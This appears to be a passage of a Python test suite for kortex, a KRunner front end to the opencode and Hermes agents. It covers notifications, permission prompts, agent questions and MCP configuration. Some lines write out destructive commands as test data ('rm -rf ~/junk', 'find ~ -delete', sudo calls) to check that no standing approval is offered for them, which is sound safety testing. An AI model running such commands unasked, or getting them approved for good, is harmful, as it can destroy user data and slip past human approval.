        with mock.patch.object(kortex, "find_opencode", side_effect=kortex.AgentError("opencode is not installed")):
            k.panel()
        self.assertEqual(desk.launched, [])
        self.assertEqual(desk.notes[-1][:2], ("kortex: the panel did not open", "opencode is not installed"))
        rows = k.match("kortex › ")
        self.assertEqual((rows[0][1], rows[0][4]["subtext"]), ("opencode is not installed", "The panel did not open"))
        clock.t += kortex.SHOW_PROBLEM
        k.tick()
        self.assertEqual([m[0] for m in k.match("kortex › ")], ["answer"])  # gone once the agent answers again

    def test_a_failed_answer_shows_its_row_again(self):
        k, oc, _desk, _clock = new()
        k.run("ask" + SEP + "x", "")
        oc.history, oc.state, oc.pending = [user("x")], ("busy", ""), [PERMISSION]
        k.match("kortex › ")
        oc.reply = mock.Mock(side_effect=kortex.AgentError("opencode is not running"))
        k.run("permission" + SEP + "per_1", "allow-once")
        rows = k.match("kortex › ")
        self.assertEqual([(m[0], m[4]["subtext"]) for m in rows][:2],
                         [("problem", "Not answered"), ("permission" + SEP + "per_1", "Asks first")])

    def test_one_panel_at_a_time(self):
        # Each Meta+Shift+A opened another full-height panel, and a quick second press
        # left the first undocked.
        k, _oc, desk, _clock = new()
        with mock.patch.object(kortex, "find_opencode", return_value="/usr/bin/opencode"):
            k.panel()
            k.panel()  # open on it: docked and brought to the front again
            self.assertEqual((len(desk.launched), desk.docked), (1, [4242, 4242]))
            k.run("ask" + SEP + "x", "")
            k.panel()  # a conversation now: the panel shows it in place of the other
            self.assertEqual((len(desk.launched), desk.closed, desk.docked[-1]), (2, [4242], 4243))
            desk.running.clear()  # closed by the user
            k.panel()
            self.assertEqual(len(desk.launched), 3)
        later = Later()
        k.background = later
        with mock.patch.object(kortex, "find_opencode", return_value="/usr/bin/opencode"):
            desk.running.clear()
            k.panel()
            k.panel()  # pressed again while the first starts
            later.run()
        self.assertEqual(len(desk.launched), 4)

    def test_list(self):
        k, *_ = new()
        ids = [m[0] for m in k.match("ai")]
        self.assertEqual(ids, ["hint", "session" + SEP + "ses_old", "handover"])
        self.assertEqual([m[0] for m in k.match("ai", menu=True)], ["hint", "session" + SEP + "ses_old"])

    def test_unreachable(self):
        k, oc, _desk, _ = new()
        oc.fail = "connection refused"
        m = k.match("ai")
        self.assertEqual(m[0][0], "problem")
        k.run("ask" + SEP + "x", "")
        self.assertIn("connection refused", k.problem)
        oc.fail = None
        self.assertEqual(k.match("ai ›")[0][0], "problem" + SEP + "x")  # Enter sends it again

    def test_teardown_after_a_run_is_ignored_once(self):
        k, _oc, _desk, clock = new()
        k.run("ask" + SEP + "x", "")
        k.match("ai ›")
        k.teardown()  # the closing the run caused
        self.assertTrue(k.viewing)
        clock.t += 0.5
        k.teardown()  # the user closed it
        self.assertFalse(k.viewing)

    def test_krunner_closed_after_a_start_menu_run_stays_closed(self):
        # The start menu's teardown may come before its run or not at all, and is not
        # KRunner's: the user closing KRunner at once must stop the refresh.
        k, oc, desk, clock = new()
        k.teardown(menu=True)
        k.run("ask" + SEP + "x", "", menu=True)
        k.match("ai ›")
        self.assertTrue(k.viewing)
        clock.t += 0.5
        k.teardown()  # the user closes KRunner
        self.assertFalse(k.viewing)
        oc.history = [user("x"), assistant(text("news"))]
        k.tick()
        self.assertEqual(desk.queries, ["kortex › "])  # not opened again

    def test_a_closed_palette_asks_nothing_once_the_agent_is_done(self):
        k, oc, _desk, clock = new()
        k.run("ask" + SEP + "x", "")
        k.match("ai ›")
        clock.t += 2
        k.teardown()
        oc.history = [user("x"), assistant(text("done"))]
        k.tick()  # the request is followed until it is answered
        self.assertIsNone(k.asked_at)
        fetched = oc.services_added
        for _ in range(5):
            k.tick()
        self.assertEqual(oc.services_added, fetched)  # nothing more to ask while KRunner is closed
        k.match("ai ›")  # a look at the conversation fetches it again
        self.assertGreater(oc.services_added, fetched)

    def test_an_open_palette_on_a_finished_answer_asks_once(self):
        k, oc, _desk, clock = new()
        k.run("ask" + SEP + "x", "")
        k.match("ai ›")
        clock.t += 2
        oc.history = [user("x"), assistant(text("done"))]
        k.tick()  # followed until answered
        k.tick()  # one more look at the finished answer
        fetched = oc.services_added
        for _ in range(5):
            k.tick()
        self.assertEqual(oc.services_added, fetched)  # KRunner open on it, nothing changes
        k.match("ai ›")  # a new look fetches it again
        self.assertGreater(oc.services_added, fetched)

    def test_meta_a_opens_the_conversation_while_a_request_runs(self):
        k, oc, desk, clock = new()
        k.open()
        # nothing runs: `ai`, whose rows say how to ask; KRunner calls no runner for an
        # empty field, so an empty one showed nothing at all
        self.assertEqual(desk.queries, ["ai "])
        self.assertEqual(k.match("ai ")[0][0], "hint")
        k.run("ask" + SEP + "x", "")
        oc.state = ("busy", "")
        k.match("ai ›")
        clock.t += 2
        k.teardown()
        k.tick()
        k.open()
        self.assertEqual(desk.queries[-1], "kortex › ")
        oc.history, oc.state = [user("x"), assistant(text("done"))], ("idle", "")
        k.tick()
        k.open()
        self.assertEqual(desk.queries[-1], "ai ")  # answered: Meta+A is for the next request

    def test_the_start_menu_closing_late_keeps_the_conversation_on_screen(self):
        k, oc, desk, clock = new()
        k.run("ask" + SEP + "x", "", menu=True)
        k.match("ai ›")
        clock.t += 3
        k.teardown(menu=True)
        oc.history = [user("x"), assistant(text("news"))]
        k.tick()
        self.assertEqual(len(desk.queries), 2)  # KRunner gets the news

    def test_tick_reopens_only_on_change(self):
        k, oc, desk, _clock = new()
        k.run("ask" + SEP + "x", "")
        oc.history = [user("x")]
        oc.state = ("busy", "")
        k.match("ai ›")
        before = len(desk.queries)
        k.tick()
        self.assertEqual(len(desk.queries), before)
        oc.history = [user("x"), assistant(text("hel"))]
        k.tick()
        # KRunner asks again only for a query that differs from the one it shows
        self.assertNotEqual(desk.queries[-1], "kortex › ")
        self.assertEqual(k.parse(desk.queries[-1]), ("view", ""))
        self.assertEqual(len(desk.queries), before + 1)
        k.match(desk.queries[-1])
        oc.history = [user("x"), assistant(text("hello"))]
        k.tick()
        self.assertEqual(desk.queries[-1], "kortex › ")

    def test_the_seconds_count_while_the_agent_works(self):
        k, oc, desk, clock = new()
        k.run("ask" + SEP + "x", "")
        oc.history = [user("x")]
        oc.state = ("busy", "")
        k.match("kortex ›")
        k.tick()
        before = len(desk.queries)
        k.tick()
        self.assertEqual(len(desk.queries), before)
        clock.t += 1
        k.tick()  # a second later: KRunner shows it again
        self.assertEqual(len(desk.queries), before + 1)
        self.assertEqual(k.match(desk.queries[-1])[0][1], "Working · 1 s")
        oc.pending = [PERMISSION]
        k.tick()
        k.match(desk.queries[-1])
        before = len(desk.queries)
        clock.t += 5
        k.tick()  # an Allow row holds still to be clicked
        self.assertEqual(len(desk.queries), before)

    def test_a_follow_up_being_typed_is_never_rewritten(self):
        k, oc, desk, clock = new()
        k.run("ask" + SEP + "x", "")
        oc.history = [user("x")]
        oc.state = ("busy", "")
        k.match("kortex › change the boot ord")
        before = len(desk.queries)
        for _ in range(3):  # the seconds count on, the answer arrives: the field stays the user's
            clock.t += 1
            k.tick()
        oc.history = [user("x"), assistant(text("done"))]
        k.tick()
        self.assertEqual(len(desk.queries), before)
        # each key shows what is new, and once the follow-up is gone the refreshes go on
        self.assertEqual(k.match("kortex › change the boot order")[0][0], "continue" + SEP + "change the boot order")
        k.match("kortex › ")
        oc.history = [user("x"), assistant(text("done, and more"))]
        k.tick()
        self.assertEqual(len(desk.queries), before + 1)
        self.assertEqual(desk.queries[-1], "kortex ›" + kortex.JOINER + " ")

    def test_a_refresh_is_dropped_once_krunner_calls_again(self):
        k, oc, desk, clock = new()
        k.run("ask" + SEP + "x", "")
        oc.history = [user("x")]
        oc.state = ("busy", "")
        k.match("kortex › ")
        clock.t += 1
        k.tick()
        self.assertTrue(desk.still())  # nothing typed since: it goes out
        k.match("c")  # typed over the conversation before the refresh went out
        self.assertFalse(desk.still())
        k.match("kortex › ")
        clock.t += 1
        k.tick()
        k.teardown()  # the field emptied, or KRunner closed
        self.assertFalse(desk.still())

    def test_an_answered_request_a_late_fetch_brings_back_is_not_told_of(self):
        k, oc, desk, clock = new()
        k.run("ask" + SEP + "x", "")
        oc.state, oc.pending = ("busy", ""), [PERMISSION]
        k.match("ai ›")
        k.run("permission" + SEP + "per_1", "allow-once")
        self.assertEqual(oc.replies, [("per_1", "once")])
        clock.t += 2
        k.teardown()  # the user closes KRunner while opencode still lists the request
        k.tick()
        k.tick()
        self.assertFalse(any(n[0] == "kortex asks first" for n in desk.notes))
        self.assertEqual(k.current()["permissions"], [])

    def test_tick_notifies_when_closed(self):
        k, oc, desk, _clock = new()
        k.run("ask" + SEP + "x", "")
        oc.pending = [PERMISSION]
        k.tick()
        k.tick()
        self.assertEqual(len(desk.notes), 1)
        self.assertEqual(desk.notes[0][0], "kortex asks first · Runs a command")
        self.assertIn("patina theme mode light", desk.notes[0][1])
        oc.pending = [dict(PERMISSION, id="per_2", metadata={"command": "ls <x; rm -r y >z"})]
        k.tick()
        self.assertIn("this command: ls &lt;x; rm -r y &gt;z", desk.notes[1][1])  # the body is markup too
        oc.state = ("busy", "")
        oc.history = [user("x"), assistant(text("I'll switch to the light theme."),
                                           tool("bash", "running", command="kwriteconfig6 --key x y"))]
        oc.pending = [dict(PERMISSION, id="per_3", metadata={"command": "kwriteconfig6 --key x y"})]
        k.tick()
        self.assertEqual(desk.notes[-1][1], "Allow: I'll switch to the light theme.<br>kwriteconfig6 --key x y")  # as in the palette
        k.show(2)  # its Show
        self.assertEqual(desk.queries[-1], "kortex › ")
        k.show(99)  # another program's notification
        self.assertEqual(len(desk.queries), 2)

    def test_a_notification_follows_the_request_while_krunner_is_closed(self):
        k, oc, desk, clock = new()
        k.run("ask" + SEP + "why is my wifi slow", "")
        k.match("kortex ›")
        clock.t += 2
        k.teardown()  # the user clicks elsewhere
        oc.history = [user("why is my wifi slow"), assistant(reasoning("Let me look"))]
        oc.state = ("busy", "")
        k.tick()
        self.assertEqual(desk.notes, [])  # not at once
        clock.t += 1
        k.tick()
        k.tick()
        self.assertEqual(len(desk.notes), 1)
        summary, body, _replaces, transient = desk.notes[0]
        self.assertEqual((summary, transient), ("kortex is working on it", True))
        self.assertIn("why is my wifi slow", body)
        oc.history[1]["parts"].append(text("It runs on 2.4 GHz <slow>."))
        oc.state = ("idle", "")
        k.tick()
        self.assertEqual(desk.notes[1], ("kortex answered", "It runs on 2.4\u00a0GHz &lt;slow&gt;.", 1, False))
        k.tick()
        self.assertEqual(len(desk.notes), 2)
        k.show(2)
        self.assertEqual(desk.queries[-1], "kortex › ")

    def test_a_follow_up_is_not_answered_by_the_answer_before_it(self):
        # What kortex knew of the conversation when a follow-up was sent held the last
        # answer: a follow-up that repeats the request read as replied to, at once.
        k, oc, desk, _clock = new()
        k.run("ask" + SEP + "try again", "", menu=True)
        oc.history = [user("try again"), assistant(text("first answer"))]
        k.tick()
        self.assertEqual(desk.notes[-1][:2], ("kortex answered", "first answer"))
        k.run("continue" + SEP + "try again", "", menu=True)
        self.assertIsNone(k.current())  # nothing is known of the conversation yet
        k.follow()
        self.assertEqual(len(desk.notes), 1)
        oc.history += [user("try again")]
        oc.state = ("busy", "")
        k.tick()
        self.assertEqual(len(desk.notes), 1)
        oc.history += [assistant(text("second answer"))]
        oc.state = ("idle", "")
        k.tick()
        self.assertEqual(desk.notes[-1][:2], ("kortex answered", "second answer"))

    def test_another_conversation_ends_the_following_of_a_request(self):
        k, oc, desk, clock = new()
        k.run("ask" + SEP + "why is my wifi slow", "")
        oc.history, oc.state = [user("why is my wifi slow")], ("busy", "")
        k.run("session" + SEP + "ses_old", "")  # an older conversation from the list
        k.teardown()
        clock.t += 2
        k.teardown()  # the user closes KRunner
        clock.t += 10
        k.tick()
        k.tick()
        self.assertEqual(desk.notes, [])  # no "working on it" for a conversation that is not asked

    def test_a_request_left_for_a_new_one_is_still_told_of(self):
        # An essay asked, then "what is 3+3?" in a new conversation: the essay's end was
        # told of nowhere.
        k, oc, desk, clock = new()
        histories = {"ses_1": [user("write an essay")], "ses_2": [user("what is 3+3?")]}
        states = {"ses_1": ("busy", ""), "ses_2": ("busy", "")}
        oc.messages, oc.status = histories.get, states.get
        k.run("ask" + SEP + "write an essay", "", menu=True)
        clock.t += 6
        k.tick()
        self.assertEqual(desk.notes[-1][0], "kortex is working on it")
        k.run("ask" + SEP + "what is 3+3?", "", menu=True)
        self.assertEqual((k.session, k.request, list(k.earlier)), ("ses_2", "what is 3+3?", ["ses_1"]))
        histories["ses_2"].append(assistant(text("6")))
        states["ses_2"] = ("idle", "")
        k.tick()
        self.assertEqual(desk.notes[-1][:2], ("kortex answered", "6"))
        oc.pending = [dict(PERMISSION, sessionID="ses_1")]
        histories["ses_1"].append(assistant(text("I'll save it.")))
        k.tick()
        self.assertEqual(desk.notes[-1][:2], ("kortex asks first · Runs a command",
                                              "write an essay<br>Allow: I'll save it.<br>patina theme mode light"))
        # answered where it is, as the current conversation's step (it had only Show)
        self.assertEqual(desk.buttons[-1], [("allow-once", kortex.ALLOW_ONCE), ("deny", kortex.DENY)])
        # and seen in the palette, with a row that switches to it
        row = next(m for m in k.match("kortex ›") if m[0] == "session" + SEP + "ses_1")
        self.assertEqual(row[1], "Another request waits for your answer: write an essay")
        k.act(len(desk.notes), "allow-once")
        self.assertEqual(oc.replies, [("per_1", "once")])
        self.assertEqual(k.session, "ses_2")  # answered without leaving this conversation
        self.assertNotIn("session" + SEP + "ses_1", [m[0] for m in k.match("kortex ›")])
        oc.pending = []
        histories["ses_1"][-1]["parts"].append(text("Here is the essay."))
        states["ses_1"] = ("idle", "")
        k.tick()
        self.assertEqual(desk.notes[-1][:2], ("kortex answered", "write an essay<br>Here is the essay."))
        self.assertEqual(k.earlier, {})
        k.show(len(desk.notes))  # its Show opens that conversation
        self.assertEqual((k.session, desk.queries[-1]), ("ses_1", "kortex › "))
        self.assertIsNone(k.asked_at)  # what was asked in ses_2 was answered already

    def test_a_conversation_picked_from_the_list_keeps_following_the_one_left(self):
        k, oc, _desk, clock = new()
        k.run("ask" + SEP + "why is my wifi slow", "")
        oc.history, oc.state = [user("why is my wifi slow")], ("busy", "")
        k.run("session" + SEP + "ses_old", "")
        self.assertEqual(k.earlier, {"ses_1": ("why is my wifi slow", clock.t)})
        k.run("session" + SEP + "ses_1", "")  # back to it: it is followed here again
        self.assertEqual((k.earlier, k.request, k.asked_at), ({}, "why is my wifi slow", clock.t))

    def test_the_journal_tells_how_a_request_went(self):
        k, oc, desk, clock = new()
        with mock.patch.object(kortex, "log") as logged:
            k.run("ask" + SEP + "x", "")
            k.match("kortex ›")
            oc.history, oc.state, oc.pending = [user("x")], ("busy", ""), [PERMISSION]
            k.tick()
            k.tick()
            k.match(desk.queries[-1])  # KRunner asks again for what kortex showed it
            k.match(desk.queries[-1])
            oc.history, oc.state, oc.pending = [user("x"), assistant(text("done"))], ("idle", ""), []
            clock.t += 4
            k.tick()
        self.assertEqual([c.args[0] for c in logged.call_args_list], [
            "asking opencode", "opencode asks first: bash",
            "KRunner asked again: the palette follows the conversation", "kortex answered after 4 s"])

    def test_the_notification_tells_how_a_task_ended(self):
        k, oc, desk, _clock = new()
        k.run("ask" + SEP + "install photocraft", "", menu=True)
        oc.history = [user("install photocraft"), assistant(
            text("PhotoCraft comes with the ArtCraft Launcher. " + "x" * 400), tool("bash", command="patina install"),
            text("The launcher is open: pick PhotoCraft there."))]
        k.tick()
        self.assertEqual(desk.notes[-1][1], "The launcher is open: pick PhotoCraft there.")
        oc.history = [user("explain"), assistant(text("y" * 500))]
        k.run("ask" + SEP + "explain", "", menu=True)
        k.tick()
        self.assertEqual(desk.notes[-1][1], "y" * (kortex.MAX_NOTE - 1) + "…")  # a long answer from its start
        oc.history = [user("explain"), assistant(text("A **compressed block device** is " + "fast " * 80))]
        k.run("ask" + SEP + "explain", "", menu=True)
        k.tick()
        # its Markdown read, as in the palette, and cut at a word's end
        self.assertTrue(desk.notes[-1][1].startswith("A <b>compressed block device</b> is fast fast"))
        self.assertTrue(desk.notes[-1][1].endswith("fast…"))

    def test_an_answer_on_screen_needs_no_notification(self):
        k, oc, desk, clock = new()
        k.run("ask" + SEP + "x", "")
        k.match("kortex ›")
        clock.t += 30
        oc.history = [user("x"), assistant(text("done"))]
        k.tick()
        oc.history = [user("x"), assistant(error={"name": "APIError", "data": {"message": "rate limited"}})]
        k.run("continue" + SEP + "x", "")
        k.tick()
        self.assertEqual(desk.notes, [])

    def test_a_stopped_agent_is_told_of(self):
        k, oc, desk, _clock = new()
        k.run("ask" + SEP + "x", "", menu=True)  # KRunner never opened
        oc.history = [user("x"), assistant(error={"name": "APIError", "data": {"message": "overloaded"}})]
        k.tick()
        self.assertEqual(desk.notes, [("kortex stopped", "overloaded", 0, False)])

    def test_a_question_of_the_agent_is_answered_in_the_palette(self):
        k, oc, desk, _clock = new()
        k.run("ask" + SEP + "file a ticket", "")
        oc.history, oc.state = [user("file a ticket"), assistant(tool("question", "running"))], ("busy", "")
        oc.asking = [{"id": "que_1", "index": 0, "of": 1, "question": "Which team?", "options": ["Design", "Platform"]}]
        k.match("kortex ›")
        rows = k.match("kortex ›")
        option = next(m for m in rows if m[1] == "Platform")
        self.assertIsNone(k.elapsed())  # the rows hold still to be picked
        k.run(option[0], "")
        self.assertEqual(oc.answered, [("que_1", [["Platform"]])])
        self.assertFalse([m for m in k.match("kortex ›") if m[0].startswith("option")])
        # typed in place of a pick: the words after the marker are the answer, not a new request
        oc.asking = [{"id": "que_2", "index": 0, "of": 1, "question": "Which title?", "options": []}]
        k.tick()
        typed = k.match("kortex › Favicon is blurry")[0]
        self.assertEqual((typed[1], typed[4]["subtext"]), ("Favicon is blurry", "Your answer · Enter"))
        k.run(typed[0], "")
        self.assertEqual(oc.answered[-1], ("que_2", [["Favicon is blurry"]]))
        self.assertEqual(oc.asked, [("ses_1", "file a ticket")])  # nothing new was asked
        self.assertEqual(desk.notes, [])

    def test_a_request_of_several_questions_is_answered_once_all_are(self):
        k, oc, _desk, _clock = new()
        k.run("ask" + SEP + "x", "")
        oc.history, oc.state = [user("x")], ("busy", "")
        oc.asking = [{"id": "que_1", "index": 0, "of": 2, "question": "Team?", "options": ["Design"]},
                     {"id": "que_1", "index": 1, "of": 2, "question": "Priority?", "options": ["high", "low"]}]
        k.match("kortex ›")
        first = next(m for m in k.match("kortex ›") if m[0].startswith("option"))
        k.run(first[0], "")
        self.assertEqual(oc.answered, [])  # the second is still to answer
        k.tick()  # the agent still lists both; the first has its answer
        rows = k.match("kortex ›")
        self.assertEqual(rows[0][1], "kortex asks: Priority?")
        k.run(next(m for m in rows if m[1] == "low")[0], "")
        self.assertEqual(oc.answered, [("que_1", [["Design"], ["low"]])])

    def test_a_question_reaches_a_closed_krunner(self):
        k, oc, desk, _clock = new()
        k.run("ask" + SEP + "x", "", menu=True)
        oc.history, oc.state = [user("x")], ("busy", "")
        oc.asking = [{"id": "que_1", "index": 0, "of": 1, "question": "Which team?", "options": ["Design"]}]
        k.tick()
        k.tick()
        self.assertEqual([n[:2] for n in desk.notes], [("kortex asks you", "Which team?<br>• Design")])

    def test_stop_ends_what_the_agent_does(self):
        k, oc, _desk, _clock = new()
        k.run("ask" + SEP + "x", "")
        oc.history, oc.state = [user("x"), assistant(text("on it"))], ("busy", "")
        k.match("kortex ›")
        row = k.match("kortex ›")[0]
        self.assertEqual(row[4]["actions"], ["terminal", "stop"])
        k.run("answer", "stop")
        self.assertEqual(oc.aborted, ["ses_1"])

    def test_a_server_that_exits_ends_the_request(self):
        # kortex said "working" until it stopped itself a quarter of an hour later.
        k, oc, desk, clock = new()
        k.run("ask" + SEP + "x", "", menu=True)
        oc.history, oc.state = [user("x")], ("busy", "")
        k.tick()
        oc.gone, oc.url = True, None
        clock.t += 5
        k.tick()
        self.assertEqual(desk.notes[-1][:2], ("kortex stopped", "opencode stopped while it worked; ask again"))
        self.assertIsNone(k.asked_at)
        k.tick()
        self.assertEqual(len([n for n in desk.notes if n[0] == "kortex stopped"]), 1)

    def test_a_put_off_request_is_told_of_once(self):
        k, oc, desk, clock = new()
        k.run("ask" + SEP + "x", "", menu=True)
        oc.history, oc.state = [user("x")], ("retry", "Free limit reached · next try 00:39")
        clock.t += 5
        k.tick()
        k.tick()
        waits = [n for n in desk.notes if n[0] == "kortex waits for the provider"]
        self.assertEqual(len(waits), 1)
        self.assertIn("next try 00:39", waits[0][1])
        self.assertFalse(waits[0][3])  # it stays in the history

    def test_an_older_answer_is_not_the_reply(self):
        k, oc, desk, _clock = new()
        k.run("ask" + SEP + "first", "", menu=True)
        oc.history = [user("first"), assistant(text("old"))]
        k.tick()
        k.run("continue" + SEP + "second", "", menu=True)
        k.tick()  # the agent has not stored the request yet: its last reply is the old one
        self.assertEqual(len(desk.notes), 1)
        oc.history += [user("second"), assistant(text("new"))]
        k.tick()
        self.assertEqual(desk.notes[-1][:2], ("kortex answered", "new"))

    def test_idle(self):
        k, oc, _desk, clock = new()
        self.assertFalse(k.idle())
        clock.t += kortex.IDLE_EXIT + 1
        self.assertTrue(k.idle())
        k.session = "ses_1"
        oc.state = ("busy", "")
        k.tick()  # kortex knows the status from its last request
        self.assertFalse(k.idle())


class Later:
    """The worker thread, held: requests to the agent wait until the test lets them run."""

    def __init__(self):
        self.jobs = []

    def __call__(self, work, then):
        self.jobs.append((work, then))

    def run(self):
        while self.jobs:
            kortex.at_once(*self.jobs.pop(0))


def held():
    k, oc, desk, clock = new()
    k.background = later = Later()
    return k, oc, desk, clock, later


class Background(unittest.TestCase):
    """KRunner never waits for the agent: it gets what kortex knows, and the news later."""

    def test_a_request_shows_a_waiting_row_until_the_agent_answers(self):
        k, oc, desk, _clock, later = held()
        k.run("ask" + SEP + "x", "")
        self.assertEqual(desk.queries, ["kortex › "])  # KRunner opens on the conversation at once
        self.assertEqual(oc.created, [])  # while nothing has reached the agent yet
        self.assertEqual([m[0] for m in k.match("ai ›")], ["waiting"])
        later.run()
        self.assertEqual(oc.asked, [("ses_1", "x")])
        oc.history = [user("x"), assistant(text("done"))]
        k.tick()  # the request has reached the agent: KRunner asks again
        self.assertEqual(len(desk.queries), 2)
        for _ in range(3):  # every keystroke is a match; the agent is asked once
            self.assertEqual([m[0] for m in k.match(desk.queries[-1])], ["waiting"])
        self.assertEqual(len(later.jobs), 1)
        later.run()
        k.tick()
        self.assertEqual(len(desk.queries), 3)
        [answer] = k.match(desk.queries[-1])
        self.assertEqual((answer[0], answer[1]), ("answer", "done"))

    def test_ai_lists_the_conversations_once_the_agent_answers(self):
        k, _oc, desk, _clock, later = held()
        self.assertEqual([m[0] for m in k.match("ai")][:2], ["hint", "waiting"])
        later.run()
        k.tick()
        self.assertEqual(desk.queries, ["ai" + kortex.JOINER + " "])  # `ai` still, as a query that differs
        self.assertEqual([m[0] for m in k.match(desk.queries[-1])], ["hint", "session" + SEP + "ses_old", "handover"])
        later.run()
        k.tick()
        self.assertEqual(len(desk.queries), 1)  # nothing new

    def test_an_answered_permission_leaves_the_view_at_once(self):
        k, oc, _desk, _clock, later = held()
        k.run("ask" + SEP + "x", "")
        oc.pending = [PERMISSION]
        later.run()
        k.match("ai ›")
        later.run()
        self.assertEqual(k.match("ai ›")[0][0], "permission" + SEP + "per_1")
        k.run("permission" + SEP + "per_1", "allow-once")
        self.assertNotIn("permission" + SEP + "per_1", [m[0] for m in k.match("ai ›")])
        later.run()
        self.assertEqual(oc.replies, [("per_1", "once")])

    def test_not_idle_while_a_request_is_on_its_way(self):
        k, _oc, _desk, clock, later = held()
        k.run("ask" + SEP + "x", "")
        clock.t += kortex.IDLE_EXIT + 1
        self.assertFalse(k.idle())
        later.run()
        self.assertFalse(k.idle())  # the agent's server is asked whether anything of it works
        later.run()
        self.assertTrue(k.idle())

    def test_a_failed_request_shows_why(self):
        k, oc, desk, _clock, later = held()
        oc.fail = "opencode did not answer within 30 seconds"
        k.run("ask" + SEP + "x", "")
        k.match("ai ›")
        later.run()
        k.tick()
        self.assertEqual(len(desk.queries), 2)
        problem = k.match(desk.queries[-1])[0]
        self.assertEqual((problem[0], problem[4]["subtext"]), ("problem" + SEP + "x", "Not sent · Enter asks again"))
        self.assertIn("30 seconds", problem[1])
        oc.fail = None
        k.run(problem[0], "")  # Enter sends it again
        later.run()
        self.assertEqual(oc.asked, [("ses_1", "x")])


class Services(unittest.TestCase):
    """MCP servers added to opencode's configuration reach the running server."""

    def setUp(self):
        self.dir = tempfile.TemporaryDirectory()
        self.env = mock.patch.dict(os.environ, {"XDG_CONFIG_HOME": self.dir.name})
        self.env.start()
        self.config = Path(self.dir.name) / "opencode" / "opencode.json"
        self.config.parent.mkdir()
        self.config.write_text('{"model": "ollama/qwen3.5"}')
        self.oc = kortex.Opencode("http://127.0.0.1:4096", None)
        self.oc.config_seen = kortex.mtime(self.config)  # as a server kortex started read it
        self.calls = []
        self.running = {}

        def request(method, path, body=None, start=True, timeout=10):
            self.calls.append((method, path, body))
            return self.running if method == "GET" else {}
        self.oc.request = request

    def tearDown(self):
        self.env.stop()
        self.dir.cleanup()

    def write(self, mcp):
        self.config.write_text(kortex.json.dumps({"model": "ollama/qwen3.5", "mcp": mcp}))
        os.utime(self.config, ns=(self.oc.config_seen + 10**9,) * 2)

    def test_nothing_changed_asks_nothing(self):
        self.oc.add_services()
        self.assertEqual(self.calls, [])

    def test_a_new_server_is_added_and_others_are_left(self):
        linear = {"type": "remote", "url": "https://mcp.linear.app/mcp"}
        self.running = {"notion": {"status": "connected"}}
        self.write({"linear": linear, "notion": {"type": "remote", "url": "https://mcp.notion.com/mcp"},
                    "github": {"type": "remote", "url": "https://api.githubcopilot.com/mcp/", "enabled": False}})
        self.oc.add_services()
        self.assertEqual(self.calls, [("GET", "/mcp", None), ("POST", "/mcp", {"name": "linear", "config": linear})])
        self.calls.clear()
        self.oc.add_services()  # once per change of the file
        self.assertEqual(self.calls, [])

    def test_a_busy_opencode_gets_the_server_once_it_answers(self):
        linear = {"type": "remote", "url": "https://mcp.linear.app/mcp"}
        self.write({"linear": linear})
        with mock.patch.object(self.oc, "request", side_effect=kortex.Busy("busy")), self.assertRaises(kortex.Busy):
            self.oc.add_services()
        self.oc.add_services()  # it was given up on until the file changed again
        self.assertEqual(self.calls[-1], ("POST", "/mcp", {"name": "linear", "config": linear}))

    def test_secrets_are_filled_in_as_opencode_fills_them(self):
        # patina's GitHub and Nextcloud presets name a token file; POST /mcp takes the
        # config as it is, so a placeholder sent unfilled reached the server literally.
        token = Path(self.dir.name) / "github.token"
        token.write_text("ghp_secret\n")
        (self.config.parent / "nc.token").write_text("app-password")
        self.write({"github": {"type": "remote", "url": "https://api.githubcopilot.com/mcp/",
                               "headers": {"Authorization": "Bearer {file:" + str(token) + "}"}},
                    "nextcloud": {"type": "local", "command": ["uvx", "nextcloud-mcp-server"],
                                  "environment": {"NEXTCLOUD_PASSWORD": "{file:nc.token}",
                                                  "NEXTCLOUD_HOST": "{env:KORTEX_TEST_HOST}"}}})
        with mock.patch.dict(os.environ, {"KORTEX_TEST_HOST": "https://cloud.example.org"}):
            self.oc.add_services()
        posted = {body["name"]: body["config"] for method, _path, body in self.calls if method == "POST"}
        self.assertEqual(posted["github"]["headers"]["Authorization"], "Bearer ghp_secret")
        self.assertEqual(posted["nextcloud"]["environment"],
                         {"NEXTCLOUD_PASSWORD": "app-password", "NEXTCLOUD_HOST": "https://cloud.example.org"})

    def test_a_file_opencode_reads_but_json_does_not_is_left_alone(self):
        self.config.write_text('{"mcp": {} // a comment\n}')
        os.utime(self.config, ns=(self.oc.config_seen + 10**9,) * 2)
        self.oc.add_services()
        self.assertEqual(self.calls, [])

    def test_no_server_yet_waits_for_its_start(self):
        self.oc.url = None
        self.write({"linear": {"type": "remote", "url": "https://mcp.linear.app/mcp"}})
        self.oc.add_services()
        self.assertEqual(self.calls, [])

    def test_runner_adds_services_before_it_asks(self):
        k, oc, _, _ = new()
        k.run("ask" + SEP + "file a ticket", "")
        self.assertEqual(oc.services_added, 1)
        self.assertEqual(oc.asked, [("ses_1", "file a ticket")])


def hermes_event(**fields):
    return "data: " + kortex.json.dumps(fields) + "\n"


class HermesBackend(unittest.TestCase):
    """Hermes Agent's API server: its events, messages and approvals in kortex's terms."""

    def setUp(self):
        self.h = kortex.Hermes("http://127.0.0.1:8642", "key")
        self.calls = []
        self.answers = {}

        def request(method, path, body=None, start=True, timeout=10):
            self.calls.append((method, path, body))
            return self.answers.get(path, {})
        self.h.request = request

    def test_always_is_not_offered_on_hermes_rows_of_sudo_and_the_like(self):
        # Hermes keeps an Always for good, for the kind of command that asked: one Always
        # on `sudo -A apt-get clean` let every later sudo run unasked.
        def asked(command, why="sudo with privilege flag (stdin/askpass/shell/list)"):
            return {"id": "req_1", "sessionID": "ses_1", "run": "run_1", "permission": why, "patterns": [command]}
        for command in ("sudo -A apt-get clean", "rm -rf ~/junk", "bash -ic 'type ll'", "ls /tmp; sudo -A umount /home/u/Downloads",
                        "out=$(true) && rm /tmp/backup.iso", "python3 - <<'EOF'"):
            self.assertFalse(kortex.always_offered(asked(command)), command)
            rows = kortex.view({"messages": [], "status": ("busy", ""), "permissions": [asked(command)]})
            self.assertNotIn("always", kinds(rows))
        # Only a command that looks, whatever it is given: a copy, a flatpak install or a
        # service's tool are changes.
        for command in ("update_issue {\"id\":\"PLA-1\"}", "cp ~/.bashrc ~/.bashrc.bak",
                        "flatpak install --user -y flathub org.kde.kalk", "find ~ -delete"):
            self.assertFalse(kortex.always_offered(asked(command, "tracker")), command)
        for command in ("df -h ~/.cache", "ls -la /tmp", "systemctl status ssh"):
            self.assertTrue(kortex.always_offered(asked(command, "tracker")), command)
        for command in ("du -sh ~/.cache", "ls -la /tmp | wc -l"):  # --files0-from prints a file
            self.assertFalse(kortex.always_offered(asked(command, "tracker")), command)

